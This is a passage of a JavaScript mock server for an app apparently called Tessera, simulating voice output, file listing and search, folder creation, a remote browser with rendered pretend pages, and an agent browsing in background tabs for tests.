    if (engine === 'openrouter') return { audio: Buffer.from('ID3 mock mp3').toString('base64'), mime: 'audio/mpeg', ms: 0 };
    const count = state.voiceBench ? 38_400 : 16_000;
    const bytes = Buffer.alloc(44 + count * 2); bytes.write('RIFF'); bytes.writeUInt32LE(bytes.length - 8, 4); bytes.write('WAVEfmt ', 8); bytes.writeUInt32LE(16, 16); bytes.writeUInt16LE(1, 20); bytes.writeUInt16LE(1, 22); bytes.writeUInt32LE(16000, 24); bytes.writeUInt32LE(32000, 28); bytes.writeUInt16LE(2, 32); bytes.writeUInt16LE(16, 34); bytes.write('data', 36); bytes.writeUInt32LE(count * 2, 40);
    if (state.voiceBench) for (let i = 0; i < count; i++) bytes.writeInt16LE(Math.round(6400 * Math.sin(i * .09) * (.65 + .35 * Math.sin(i * .003))), 44 + i * 2);
    return { audio: bytes.toString('base64'), mime: 'audio/wav', ms: count / 16 };
  },
  cancel_voice(p, conn) {
    const operation = need(p, 'operation');
    if (typeof operation !== 'string') throw badRequest('Use a short voice operation name');
    if (conn.listening?.operation === operation) conn.listening = undefined;
    // A streamed sentence stops being made, and its request fails.
    conn.speaking?.get(operation)?.cancel();
    state.voiceRequests.push({ method: 'cancel_voice', operation });
    return null;
  },
  list_dir(p) {
    let raw = String(need(p, 'path')).trim() || HOME;
    raw = expandHome(raw);
    if (!raw.startsWith('/')) raw = path.posix.join(HOME, raw);
    const dir = path.posix.normalize(raw).replace(/(.)\/+$/, '$1');
    const children = FS.get(dir);
    if (!children) {
      if (FS.get(path.posix.dirname(dir))?.get(path.posix.basename(dir)) === false) throw badRequest(`${dir} is a file, not a folder.`);
      throw badRequest(`There is no folder ${dir}.`);
    }
    return [...children]
      .map(([name, is_dir]) => ({ name, path: dir === '/' ? `/${name}` : `${dir}/${name}`, is_dir }))
      .sort((a, b) => (a.is_dir !== b.is_dir ? (a.is_dir ? -1 : 1) : a.name.toLowerCase() < b.name.toLowerCase() ? -1 : a.name.toLowerCase() > b.name.toLowerCase() ? 1 : 0));
  },
  // tools/search.rs find_files ("@" in the message box): what git ignores and hidden folders are left out.
  find_files(p) {
    if (state.findFiles === 'unknown') throw badRequest('Unknown request');
    const dir = path.posix.normalize(expandHome(String(need(p, 'path')).trim() || HOME)).replace(/(.)\/+$/, '$1');
    const query = String(need(p, 'query')).trim().toLowerCase(), all = [];
    (state.fileFinds ??= []).push(query);
    const walk = (d, at) => {
      for (const [name, is_dir] of FS.get(d) ?? []) {
        if (!is_dir) all.push(at + name);
        else if (!/^(target|node_modules)$/.test(name) && (!name.startsWith('.') || name === '.github')) walk(`${d}/${name}`, `${at}${name}/`);
      }
    };
    walk(dir, '');
    const fit = (file) => {
      const whole = file.toLowerCase(), name = path.posix.basename(whole);
      if (!query) return file.includes('/') ? -1 : 0;
      if (name.startsWith(query) || (query.includes('/') && whole.startsWith(query))) return 0;
      if (name.includes(query)) return new RegExp(`(^|[^\\p{L}\\p{N}])${query.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}`, 'u').test(name) ? 1 : 2;
      if (whole.includes(query)) return 3;
      let at = -1;
      return query.length > 2 && [...query].every((c) => (at = name.indexOf(c, at + 1)) >= 0) ? 4 : -1;
    };
    const deep = (f) => f.split('/').length;
    const found = all.map((f) => [fit(f), f]).filter(([n]) => n >= 0)
      .sort(([a, x], [b, y]) => a - b || deep(x) - deep(y) || x.length - y.length || (x < y ? -1 : 1)).map(([, f]) => f)
      .slice(0, Math.min(p.limit ?? 8, 50));
    return state.findFiles ? new Promise((done) => setTimeout(done, state.findFiles, found)) : found;
  },
  // engine.rs create_dir ("New folder" in the folder picker): one plain-named folder inside an existing one.
  // A plain name only (no slash, `.`/`..`, control or look-alike characters, at most 255 bytes), a full
  // parent that exists and isn't Tessera's own, never over something already there (conflict).
  create_dir(p) {
    const name = String(need(p, 'name')).trim();
    const hidden = /[\u200B-\u200F\u202A-\u202E\u2060-\u2064\u2066-\u2069\uFEFF]/;
    if (!name) throw badRequest('Give the folder a name.');
    if (name === '.' || name === '..') throw badRequest("That isn't a name a folder can have.");
    if (/[/\\]/.test(name)) throw badRequest("A folder's name can't hold a slash. To make a folder inside another, open that one first.");
    if (/[\u0000-\u001F\u007F-\u009F]/.test(name) || hidden.test(name)) throw badRequest("A folder's name can't hold invisible or control characters.");
    if (Buffer.byteLength(name) > 255) throw badRequest('That name is too long; use a shorter one.');
    const raw = String(need(p, 'parent')).trim();
    if (!(raw === '~' || raw.startsWith('~/') || raw.startsWith('/'))) throw badRequest('Choose where to make it first (a full path, like /home/you).');
    const dir = path.posix.normalize(expandHome(raw)).replace(/(.)\/+$/, '$1');
    const kids = FS.get(dir);
    if (!kids) throw badRequest(`There is no folder ${raw}.`);
    if (SETTINGS_PROTECTED.some((r) => dir === r || dir.startsWith(`${r}/`))) throw badRequest("That is inside Tessera's own data or settings; folders for agents go elsewhere.");
    if (kids.has(name)) throw new RpcError('conflict', `${kids.get(name) ? 'A folder' : 'A file'} called ${name} is already in ${raw}.`);
    kids.set(name, true);
    const made = dir === '/' ? `/${name}` : `${dir}/${name}`;
    FS.set(made, new Map());
    return { name, path: made, is_dir: true };
  },
};

// ─── the remote browser (Browser* protocol) ─────────────────────────────────
// No Chromium here: each url/local board gets a pretend tab whose page is
// drawn as a PNG (a coloured header, a link, a text field, a button that
// asks a question, and rows of "text" that scroll). Frames go only to
// connections attached to the board, one at a time: the next after
// `browser_ack`. Input is logged (GET /__mock/browser) and acted on:
//   link (y 80–120) → navigates to <url>/next · field (y 140–184) → focus
//   (BrowserFocus editable; input_type "email" when the URL says email) ·
//   typing shows as a bar · Enter submits (?q=…) · button (y 200–240) →
//   a confirm dialog (BrowserDialog) · wheel/touch drag scroll the rows ·
//   back/forward/reload/stop/zoom work on a history.
// The `browser` agent tool: "go to example.com", "open https://… in the
// browser", "browse …" opens a tab beside the chat (one tile), looks at it
// (snapshot) and clicks.
const BROWSER = {
  tabs: new Map(),        // board id → tab
  attached: new Map(),    // board id → Map<WsConn, { inflight: number|null, dirty: boolean }>
  log: [],                // { board_id, event } (input), { board_id, nav }, { board_id, dialog: answer }
  frames: 0,
  acks: 0,
};
const tabUrlOf = (b) => (b.content.type === 'local' ? `http://127.0.0.1:${b.content.port}${b.content.path}` : b.content.url);
const scrollDelay = (t) => Math.min(900, Math.max(0, Number(new URL(tabUrl(t)).searchParams.get('scroll-demo')) || 0));
const demoRange = { x: 180, y: 420 };
function browserTab(boardId) {
  let t = BROWSER.tabs.get(boardId);
  if (t) return t;
  const b = state.boards.get(boardId);
  if (!b || (b.content.type !== 'url' && b.content.type !== 'local')) throw notFound(`no web view \`${boardId}\``);
  const url = tabUrlOf(b);
  t = { board_id: boardId, history: [url], index: 0, loading: false, zoom: 1, scroll: 0, focus: false, text: '', mark: null, size: { w: 800, h: 600, dpr: 1, mobile: false }, frame: 0 };
  BROWSER.tabs.set(boardId, t);
  return t;
}
const tabUrl = (t) => t.history[t.index];
function tabTitle(t) {
  try { const u = new URL(tabUrl(t)); return (u.host.replace(/^www\./, '') + (u.pathname === '/' ? '' : u.pathname)).slice(0, 60); } catch { return tabUrl(t); }
}
// `check`: the page looks like a site's "prove you're a person" check (engine tab.rs FOCUS_JS); a page whose
// address mentions "challenge" or "captcha" does here, and `mock_browser_check { board_id, check }` sets it.
const tabInfo = (t) => ({ board_id: t.board_id, tab_ids: t.tab_ids ?? [], url: tabUrl(t), title: tabTitle(t), loading: t.loading, can_go_back: t.index > 0, can_go_forward: t.index < t.history.length - 1, zoom: t.zoom, favicon: null, ...(t.file_chooser ? { file_chooser: t.file_chooser, file_multiple: !!t.file_multiple } : {}), ...((t.check ?? /challenge|captcha/i.test(tabUrl(t))) ? { check: true } : {}) });
function tabChanged(t) {
  broadcast({ type: 'browser_state', tab: tabInfo(t) });
  pushFrame(t.board_id);
}
/** engine: the board follows the tab's address (no version bump for mere navigation). */
function followUrl(t) {
  const b = state.boards.get(t.board_id);
  if (!b || b.content.type !== 'url') return;
  const url = tabUrl(t);
  if (b.content.url === url) return;
  const board = { ...b, content: { type: 'url', url } };
  state.boards.set(b.id, board);
  broadcast({ type: 'board_updated', board });
}
function navigate(t, url, push = true) {
  if (push) {
    t.history = t.history.slice(0, t.index + 1);
    t.history.push(url);
    t.index = t.history.length - 1;
  }
  t.loading = true;
  t.scroll = 0;
  t.scrollX = 0;
  t.touch = null;
  t.scrollEpoch = (t.scrollEpoch ?? 0) + 1;
  t.focus = false;
  delete t.check; // as the engine: a new page is looked at afresh
  delete t.file_chooser;
  t.text = '';
  followUrl(t);
  tabChanged(t);
  sendFocus(t);
  setTimeout(() => {
    t.loading = false;
    tabChanged(t);
  }, 220);
}
function sendFocus(t) {
  const conns = BROWSER.attached.get(t.board_id);
  if (!conns) return;
  const input_type = /email/i.test(tabUrl(t)) ? 'email' : /password/i.test(tabUrl(t)) ? 'password' : 'text';
  for (const c of conns.keys()) if (clients.has(c)) c.send({ event: { type: 'browser_focus', board_id: t.board_id, editable: t.focus, input_type } });
}
function sendDialog(t, d) {
  t.dialog = d;
  const conns = BROWSER.attached.get(t.board_id);
  for (const c of conns?.keys() ?? []) if (clients.has(c)) c.send({ event: { type: 'browser_dialog', board_id: t.board_id, ...d } });
}
/** Draw the pretend page at the tab's viewport (CSS px). */
function renderTab(t) {
  const w = Math.max(16, Math.min(1600, Math.round(t.size.w)));
  const h = Math.max(16, Math.min(2000, Math.round(t.size.h)));
  // Show the same illustrated guide in the result and the browser, including
  // a phone layout. Other pages keep their working form and scroll fixtures.
  if (w > 240 && /^https?:\/\/trails\.example\.com\/?$/.test(tabUrl(t))) {
    const file = w < 600 ? 'trail-mobile.png' : 'trail.png';
    const png = fs.readFileSync(new URL(file, import.meta.url));
    return { mime: 'image/png', data: png.toString('base64'), width: png.readUInt32BE(16), height: png.readUInt32BE(20) };
  }
  const raw = Buffer.alloc((w * 3 + 1) * h, 255);
  for (let y = 0; y < h; y++) raw[y * (w * 3 + 1)] = 0;
  const fill = (x0, y0, x1, y1, [r, g, b]) => {
    x0 = Math.max(0, Math.round(x0)); y0 = Math.max(0, Math.round(y0));
    x1 = Math.min(w, Math.round(x1)); y1 = Math.min(h, Math.round(y1));
    for (let y = y0; y < y1; y++) {
      let o = y * (w * 3 + 1) + 1 + x0 * 3;
      for (let x = x0; x < x1; x++) { raw[o++] = r; raw[o++] = g; raw[o++] = b; }
    }
  };
  const z = t.zoom;
  let hash = 0;
  for (const ch of tabUrl(t)) hash = (hash * 31 + ch.charCodeAt(0)) >>> 0;
  const hue = [[40 + (hash % 120), 90 + ((hash >> 8) % 100), 150 + ((hash >> 16) % 90)]][0];
  fill(0, 0, w, 56 * z, hue); // header
  fill(16, 80 * z, w - 16, 120 * z, [60, 110, 220]); // link
  fill(16, 140 * z, w - 16, 184 * z, t.focus ? [230, 160, 40] : [170, 170, 170]); // field border
  fill(18, 142 * z, w - 18, 182 * z, [255, 255, 255]);
  if (t.text) fill(26, 154 * z, Math.min(w - 26, 26 + t.text.length * 8 * z), 170 * z, [30, 30, 30]); // typed text
  fill(16, 200 * z, Math.min(w - 16, 180), 240 * z, [215, 110, 50]); // button
  for (let i = 0; i < 60; i++) {
    const y = (260 + i * 28) * z - t.scroll;
    if (y > h) break;
    if (y + 12 * z < 0) continue;
    fill(16, y, 16 + ((w - 32) * (0.5 + ((hash >> (i % 24)) % 50) / 100)), y + 12 * z, [205, 205, 205]);
  }
  if (t.loading) fill(0, 0, w * 0.4, 3, [230, 160, 40]);
  if (t.mark) fill(t.mark.x - 3, t.mark.y - 3, t.mark.x + 3, t.mark.y + 3, [220, 30, 30]);
  const demo = scrollDelay(t);
  if (demo) {
    // The coloured rows move with the document. The two small pixels let tests read its position.
    fill(0, 0, w, h, [249, 249, 249]);
    for (let y = 30; y < h + demoRange.y; y += 37) {
      for (let x = 25; x < w + demoRange.x; x += 96) {
        const c = [(x + 62) % 160, (y + 84) % 160, 130 + (y % 70)];
        fill(x - (t.scrollX ?? 0), y - t.scroll, x + 62 - (t.scrollX ?? 0), y + 10 - t.scroll, c);
      }
    }
    // The demo's header and footer are part of the host picture, not UI overlays.
    if (new URL(tabUrl(t)).searchParams.has('fixed-bars')) {
      for (let x = 0; x < w; x += 36) {
        const rgb = x % 72 ? [24, 46, 146] : [33, 188, 115];
        fill(x, 0, x + 36, 26, rgb);
        fill(x, h - 18, x + 36, h, rgb);
      }
    }
    const x = Math.round(t.scrollX ?? 0), y = Math.round(t.scroll);
    fill(0, 0, 1, 1, [x, y & 255, y >> 8]);
  }
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(w, 0); ihdr.writeUInt32BE(h, 4); ihdr[8] = 8; ihdr[9] = 2;
  const png = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), pngChunk('IHDR', ihdr), pngChunk('IDAT', zlib.deflateSync(raw, { level: 1 })), pngChunk('IEND', Buffer.alloc(0))]);
  return { mime: 'image/png', data: png.toString('base64'), width: w, height: h,
    ...(demo ? { scroll_x: t.scrollX ?? 0, scroll_y: t.scroll, page_w: w + demoRange.x, page_h: h + demoRange.y } : {}) };
}
/** A new picture for every attached connection: now if it acknowledged the last one, else once it does. */
function pushFrame(boardId) {
  const conns = BROWSER.attached.get(boardId);
  const t = BROWSER.tabs.get(boardId);
  // On a machine's screen (`browser_show_on_screen`): its browser for web views waits.
  if (!conns || !t || state.onScreen?.has(boardId)) return;
  let pic = null;
  for (const [c, s] of conns) {
    if (!clients.has(c)) { conns.delete(c); continue; }
    if (s.inflight != null) { s.dirty = true; continue; }
    const scripted = s.video && t.videoFrames?.[s.videoAt++];
    const frame = scripted || (pic ??= renderTab(t));
    s.inflight = ++t.frame;
    s.dirty = !!scripted && s.videoAt < t.videoFrames.length;
    BROWSER.frames++;
    c.send({ event: { type: 'browser_frame', board_id: boardId, frame: s.inflight, ...(s.scrollEpoch === t.scrollEpoch ? { input_seq: s.inputSeq } : {}), ...frame } });
  }
}
function browserInput(t, ev, onScroll = () => {}) {
  const z = t.zoom;
  const delay = scrollDelay(t);
  const epoch = t.scrollEpoch;
  const after = (ms, cb) => setTimeout(() => {
    if (t.scrollEpoch === epoch && BROWSER.tabs.get(t.board_id) === t) cb();
  }, ms);
  const scroll = (dx, dy, applied = true) => {
    if (applied) onScroll();
    if (!delay) { t.scroll = Math.max(0, t.scroll + dy); pushFrame(t.board_id); return; }
    const x = Math.max(0, Math.min(demoRange.x, (t.scrollX ?? 0) + dx));
    const y = Math.max(0, Math.min(demoRange.y, t.scroll + dy));
    if (x === (t.scrollX ?? 0) && y === t.scroll) { if (applied) pushFrame(t.board_id); return; }
    t.scrollX = x;
    t.scroll = y;
    pushFrame(t.board_id);
  };
  const blocked = (x) => !!delay && x >= t.size.w * 0.74;
  const hit = (y) => (y >= 80 * z && y <= 120 * z ? 'link' : y >= 140 * z && y <= 184 * z ? 'field' : y >= 200 * z && y <= 240 * z ? 'button' : null);
  const click = (x, y) => {
    t.mark = { x, y };
    const what = hit(y);
    if (what === 'link') return navigate(t, tabUrl(t).replace(/\/?$/, '/next'));
    const was = t.focus;
    t.focus = what === 'field';
    if (t.focus !== was) sendFocus(t);
    if (what === 'button') sendDialog(t, { kind: 'confirm', message: 'Leave this page for the next one?', default: null });
    pushFrame(t.board_id);
  };
  switch (ev?.type) {
    case 'touch_settle':
      t.touch = null;
      t.fling = null;
      t.scrollGesture = ev.gesture;
      return;
    case 'scroll_step':
      if (delay && t.scrollGesture === ev.gesture) after(delay, () => {
        if (ev.horizontal) scroll(ev.position - (t.scrollX ?? 0), 0);
        else scroll(0, ev.position - t.scroll);
      });
      return;
    case 'mouse':
      if (ev.kind === 'down' && ev.button === 'left') click(ev.x, ev.y);
      else if (ev.kind === 'wheel') {
        if (blocked(ev.x)) { after(delay, () => scroll(0, 0)); return; }
        if (delay) after(delay, () => scroll(Number(ev.dx || 0), Number(ev.dy || 0)));
        else scroll(0, Number(ev.dy || 0));
      }
      return;
    case 'touch': {
      const p = ev.points?.[0];
      if (ev.kind === 'start' && p) {
        t.fling = null;
        t.touch = { x: p.x, y: p.y, moved: false, blocked: blocked(p.x), lastX: p.x, lastY: p.y, at: Date.now(), speed: 0 };
      } else if (ev.kind === 'move' && p && t.touch) {
        const drag = t.touch, now = Date.now();
        const dx = drag.lastX - p.x, dy = drag.lastY - p.y;
        if ((delay ? Math.hypot(p.x - drag.x, p.y - drag.y) : Math.abs(dy)) > 4) drag.moved = true;
        drag.speed = dy / Math.max(8, now - drag.at);
        drag.lastX = p.x;
        drag.lastY = p.y;
        drag.at = now;
        if (!drag.blocked) {
          if (delay) after(delay, () => scroll(dx, dy));
          else scroll(0, dy);
        } else if (delay) after(delay, () => scroll(0, 0));
      } else if (ev.kind === 'end' && t.touch) {
        const drag = t.touch;
        t.touch = null;
        if (!drag.moved) click(drag.x, drag.lastY);
        else if (delay && !drag.blocked && Date.now() - drag.at < 75 && Math.abs(drag.speed) >= 0.32) {
          const fling = t.fling = {};
          let speed = Math.max(-2.4, Math.min(2.4, drag.speed));
          const step = () => {
            if (t.fling !== fling || Math.abs(speed) < 0.06) return;
            scroll(0, speed * 15, false);
            speed *= 0.91;
            after(16, step);
          };
          after(delay + 16, step);
        }
      } else if (ev.kind === 'cancel') { t.touch = null; t.fling = null; }
      return;
    }
    case 'key':
      if (ev.kind !== 'down' || !t.focus) return;
      if (ev.key === 'Backspace') t.text = [...new Intl.Segmenter().segment(t.text)].slice(0, -1).map((g) => g.segment).join('');
      else if (ev.key === 'Enter') return navigate(t, `${tabUrl(t).split('?')[0]}?q=${encodeURIComponent(t.text)}`);
      else if (ev.text && !(ev.modifiers & 6)) t.text += ev.text;
      pushFrame(t.board_id);
      return;
    case 'text':
      if (t.focus) { t.text += String(ev.text ?? ''); pushFrame(t.board_id); }
      return;
  }
}
for (const [name, fn] of Object.entries({
  browser_attach(p, conn) {
    const id = String(need(p, 'board_id'));
    const t = browserTab(id);
    t.size = { w: Number(p.width) || 800, h: Number(p.height) || 600, dpr: Number(p.dpr) || 1, mobile: !!p.mobile };
    let conns = BROWSER.attached.get(id);
    if (!conns) BROWSER.attached.set(id, (conns = new Map()));
    // Attaching again (a new size) starts the frames afresh.
    conns.set(conn, { inflight: null, dirty: false, video: p.formats?.includes('video/vp8'), videoAt: 0 });
    setTimeout(() => {
      pushFrame(id);
      if (t.focus) sendFocus(t);
      // An open dialog is shown to a device that attaches meanwhile.
      if (t.dialog && clients.has(conn)) conn.send({ event: { type: 'browser_dialog', board_id: id, ...t.dialog } });
    }, 10);
    return { ...tabInfo(t), scroll_steps: true };
  },
  browser_detach(p, conn) {
    BROWSER.attached.get(String(need(p, 'board_id')))?.delete(conn);
    return null;
  },
  browser_ack(p, conn) {
    const id = String(need(p, 'board_id'));
    const s = BROWSER.attached.get(id)?.get(conn);
    BROWSER.acks++;
    if (s && s.inflight === Number(p.frame)) {
      s.inflight = null;
      if (s.dirty) pushFrame(id);
    }
    return null;
  },
  browser_input(p, conn) {
    const id = String(need(p, 'board_id'));
    const t = browserTab(id);
    BROWSER.log.push({ board_id: id, event: p.event });
    if (BROWSER.log.length > 2000) BROWSER.log.splice(0, 500);
    const s = BROWSER.attached.get(id)?.get(conn);
    const epoch = t.scrollEpoch;
    browserInput(t, p.event, () => {
      if (s && p.input_seq !== undefined) {
        s.inputSeq = p.input_seq;
        s.scrollEpoch = epoch;
      }
    });
    return null;
  },
  browser_nav(p) {
    const id = String(need(p, 'board_id'));
    const t = browserTab(id);
    const a = p.action ?? {};
    BROWSER.log.push({ board_id: id, nav: a });
    switch (a.type) {
      case 'go': {
        const c = checkBoardContent({ type: 'url', url: a.url });
        navigate(t, c.url);
        break;
      }
      case 'back': if (t.index > 0) { t.index--; navigate(t, tabUrl(t), false); } break;
      case 'forward': if (t.index < t.history.length - 1) { t.index++; navigate(t, tabUrl(t), false); } break;
      case 'reload': navigate(t, tabUrl(t), false); break;
      case 'stop': t.loading = false; tabChanged(t); break;
      case 'zoom': t.zoom = Math.max(0.25, Math.min(5, Number(a.factor) || 1)); tabChanged(t); break;
      default: throw badRequest(`unknown browser action \`${a.type}\``);
    }
    return tabInfo(t);
  },
  browser_upload(p) {
    const t=browserTab(p.board_id);
    if(t.file_chooser!==p.chooser) throw badRequest('that file chooser closed');
    const a=p.action;
    BROWSER.uploads ??= new Map();
    if(a.type==='start') {
      const total=a.files.reduce((n,f)=>n+f.size,0);
      if(total>200*1024*1024||a.files.some(f=>f.name.includes('/')||f.name.includes('\\\\')))throw badRequest('bad selected files');
      const id=hex();BROWSER.uploads.set(id,{id:p.board_id,chooser:p.chooser,total,received:0});
      BROWSER.log.push({board_id:p.board_id,upload:'start',total});return {upload:id,received:0};
    }
    const s=BROWSER.uploads.get(a.upload);
    if(!s||s.id!==p.board_id||s.chooser!==p.chooser)throw badRequest('that upload expired');
    if(a.type==='chunk') {const n=Buffer.from(a.data,'base64').length;if(n>256*1024||s.received+n>s.total)throw badRequest('chunk too large');s.received+=n;BROWSER.log.push({board_id:p.board_id,upload:'chunk',bytes:n});return {received:s.received};}
    BROWSER.uploads.delete(a.upload);
    if(a.type==='finish') {if(s.received!==s.total)throw badRequest('incomplete upload');delete t.file_chooser;tabChanged(t);}
    BROWSER.log.push({board_id:p.board_id,upload:a.type});return {received:s.received};
  },
  browser_new_tab(p) {
    const from = state.boards.get(p.board_id);
    if (!from) throw notFound('no web view');
    const b = showBoard(from.session_id, { title: '', content: { type: 'url', url: p.url }, byUser: true }, 'none');
    const t = browserTab(p.board_id), next = browserTab(b.id);
    const ids = [...(t.tab_ids ?? [p.board_id]), b.id];
    for (const id of ids) { const t = browserTab(id); t.tab_ids = ids; tabChanged(t); }
    return b;
  },
  browser_page(p) {
    const t = browserTab(String(need(p, 'board_id')));
    BROWSER.log.push({ board_id: t.board_id, page: p.action });
    if (p.action.type === 'print_pdf') return { text: 'PDF ready in the chat downloads.' };
    if (p.action.type === 'find') {
      const result = { text: '', found: p.action.text !== 'missing-word' };
      return p.action.text === 'delayed-word' ? new Promise((resolve) => later(500, () => resolve(result))) : result;
    }
    if (p.action.type === 'context') return { text: 'Report selection', link: 'https://example.test/report' };
    return { text: 'Report selection' };
  },
  mock_file_chooser(p) {
    const t = browserTab(String(need(p, 'board_id')));
    t.file_chooser = `chooser_${hex()}`;
    t.file_multiple = !!p.multiple;
    tabChanged(t);
    return null;
  },
  browser_choose_files(p) {
    const t = browserTab(String(need(p, 'board_id')));
    if (!t.file_chooser || t.file_chooser !== p.chooser) throw badRequest('that file chooser closed');
    BROWSER.log.push({ board_id: t.board_id, chooser: p.chooser, files: p.files });
    delete t.file_chooser;
    tabChanged(t);
    return null;
  },
  browser_dialog_answer(p) {
    const id = String(need(p, 'board_id'));
    const t = browserTab(id);
    BROWSER.log.push({ board_id: id, dialog: { accept: !!p.accept, text: p.text ?? null } });
    if (!t.dialog) throw badRequest('no dialog is open in this tab');
    t.dialog = null;
    broadcast({ type: 'browser_dialog_closed', board_id: id });
    if (p.accept) navigate(t, tabUrl(t).replace(/\/?$/, '/left'));
    return null;
  },
})) handlers[name] = fn;

// ─── the agent browses in background tabs ──────────────────────────────────
// The agent works in tabs of its own (no board, no tile): its `browser` results carry `details { tab, board_id:
// null, url, title, shot }` (`shot`: a small picture of the pretend page). `browser_watch { session_id, tab }` →
// Whiteboard: the user's "Watch" on a step; the tab becomes a web view with `by_user: true` that the device
// places (the mock adds no tile), and the agent carries on in it; a tab already watched or shown gives its board.
// Scenarios: "go to/browse/visit X" → background steps (open, read, click), no tile; "show me X" → open, then
// `show` (one tile beside the chat); "sign in to/log in to X" → open, then `needs_user` with a reason: the tab
// goes on screen with a confirm ask (Done / I can't) and the turn waits for it.
const AGENT_TABS = new Map(); // tab key → { key, session_id, history, index, board_id }
let agentTabN = 0;
function agentTab(sessionId, url) {
  const tab = { key: `t${++agentTabN}`, session_id: sessionId, history: [url], index: 0, board_id: null };
  AGENT_TABS.set(tab.key, tab);
  return tab;
}
/** The tab a background tab became (a web view's), once watched or shown. */
const liveTab = (tab) => (tab.board_id ? BROWSER.tabs.get(tab.board_id) : null);
const agentUrl = (tab) => { const l = liveTab(tab); return l ? tabUrl(l) : tab.history[tab.index]; };
function agentGo(tab, url) {
  const l = liveTab(tab);
  if (l) return navigate(l, url);
  tab.history = tab.history.slice(0, tab.index + 1);
  tab.history.push(url);
  tab.index = tab.history.length - 1;
}
/** A small picture of the pretend page (what a step's card shows), at most 240 px long as the server makes it. */
function pageShot(url) {
  const p = renderTab({ history: [url], index: 0, zoom: 0.6, scroll: 0, focus: false, text: '', mark: null, loading: false, size: { w: 240, h: 150 } });
  return { mime: p.mime, data: p.data, width: p.width, height: p.height };
}
// PREVIEW: as the server does, a `show` also gets a large picture of the page, stored with the chat; its result
// carries only `preview { id, mime, width, height, bytes }` and a device asks `get_page_preview { session_id, id }`
// → SnapshotImage (not found when it is gone or another chat's, so a fork's copy of the result gets none).
// `POST /__mock/page-preview?delay=MS&missing=1&omit=1`: answer slowly, answer not found, or leave `preview` out
// of new results (an older server); `GET` lists every request. PNG here where the server sends JPEG.
const PAGE_PREVIEWS = new Map(); // id → { session_id, picture }
function pagePreview(sessionId, url) {
  if (state.pagePreview?.omit) return undefined;
  const p = renderTab({ history: [url], index: 0, zoom: 1.65, scroll: 0, focus: false, text: '', mark: null, loading: false, size: { w: 1440, h: 810 } });
  const id = `art_${hex(8)}`;
  PAGE_PREVIEWS.set(id, { session_id: sessionId, picture: { mime: p.mime, data: p.data, width: p.width, height: p.height } });
  return { id, mime: p.mime, width: p.width, height: p.height, bytes: Buffer.from(p.data, 'base64').length };
}
function stepDetails(tab, action) {
  const url = agentUrl(tab);
  const preview = action === 'show' && tab.session_id ? pagePreview(tab.session_id, url) : undefined;
  return { tab: tab.key, board_id: tab.board_id, url, title: pageTitleOf(url), action, popup: false, shot: pageShot(url), ...(preview ? { preview } : {}) };
}
handlers.get_page_preview = async (p) => {
  const sid = String(need(p, 'session_id'));
  const id = String(need(p, 'id'));
  const o = state.pagePreview ?? {};
  (state.pagePreviewCalls ??= []).push({ session_id: sid, id });
  if (o.delay) await new Promise((r) => setTimeout(r, o.delay));
  if (o.fail > 0) {
    o.fail--;
    throw new RpcError('internal', 'the connection dropped');
  }
  // `corrupt=N`: the next N answers are a picture that can't be decoded (then good ones again).
  if (o.corrupt > 0) {
    o.corrupt--;
    return { mime: 'image/png', data: 'AAAAAAAAAAAAAAAA', width: 1440, height: 810 };
  }
  const got = PAGE_PREVIEWS.get(id);
  if (o.missing || !got || got.session_id !== sid) throw notFound('this picture is no longer on the server');
  return got.picture;
};
function pageTitleOf(url) {
  try { const u = new URL(url); return (u.host.replace(/^www\./, '') + (u.pathname === '/' ? '' : u.pathname)).slice(0, 60); } catch { return url; }
}
/** The tab becomes the tab of a web view board (`show`, `needs_user`, the user's Watch), page and history kept. */
function adoptTab(tab, board) {
  tab.board_id = board.id;
  const t = browserTab(board.id);
  t.history = tab.history.slice();
  t.index = tab.index;
  tabChanged(t);
  return t;
}
for (const [name, fn] of Object.entries({
  browser_watch(p) {
    const sid = String(need(p, 'session_id'));
    const key = String(need(p, 'tab'));
    const rec = state.sessions.get(sid);
    if (!rec) throw notFound(`Session not found: ${sid}`);
    const known = state.boards.get(key);
    if (known && rootSession(known.session_id) === rootSession(sid)) return known;
    const tab = AGENT_TABS.get(key);
    if (!tab || tab.session_id !== sid) throw badRequest('that tab is closed');
    if (tab.board_id && state.boards.has(tab.board_id)) return state.boards.get(tab.board_id);
    const url = agentUrl(tab);
    const board = showBoard(sid, { title: pageTitleOf(url), content: { type: 'url', url }, byUser: true }, 'none');
    adoptTab(tab, board);
    return board;
  },
})) handlers[name] = fn;

/** A plain white picture (a page that hasn't drawn anything yet). */
function blankShot(w = 240, h = 150) {
  const raw = Buffer.alloc((w * 3 + 1) * h, 255);
  for (let y = 0; y < h; y++) raw[y * (w * 3 + 1)] = 0;
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(w, 0); ihdr.writeUInt32BE(h, 4); ihdr[8] = 8; ihdr[9] = 2;
  const png = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), pngChunk('IHDR', ihdr), pngChunk('IDAT', zlib.deflateSync(raw, { level: 1 })), pngChunk('IEND', Buffer.alloc(0))]);
  return { mime: 'image/png', data: png.toString('base64'), width: w, height: h };
}
/**
 * `POST /__mock/steps-chat` → SessionInfo: a Scout chat with two long finished runs of steps, browsing in
 * background tabs (layout tests for narrow panes). Run one: 13 steps over 14 s, 1 failed, its last page
 * still white. Run two: 30 steps over about 2 minutes, 5 failed; its last browser step is the chat's latest
 * (picture + Watch). Created on demand only, so the seeded lists stay as they are.
 */
function seedStepsChat() {
  const scout = state.bots.find((b) => b.id === SCOUT);
  const t0 = now() - 20 * MIN;
  const items = [];
  let ts = t0;
  const at = (ms) => (ts += ms);
  let n = 0;
  const tabKey = `t${++agentTabN}`;
  AGENT_TABS.set(tabKey, { key: tabKey, session_id: null, history: ['https://shop.example.com/'], index: 0, board_id: null });
  const LINKS = ['Reviews', 'Sort by price', 'Kobo Clara BW', 'Show all shops', 'Next page', 'Specifications', 'PocketBook Verse', 'Compare', 'Customer photos'];
  const browse = (action, url, ms, { fail = false, blank = false } = {}) => {
    const id = `call_s${++n}`;
    const clicked = action === 'click' ? `Clicked link "${LINKS[n % 9]}" [${n % 9 + 1}].\n` : '';
    items.push({ ...A(CALL(id, 'browser', action === 'open' ? { action, url } : { action, ref: String(n % 9 + 1) })), ts: at(400) });
    items.push({
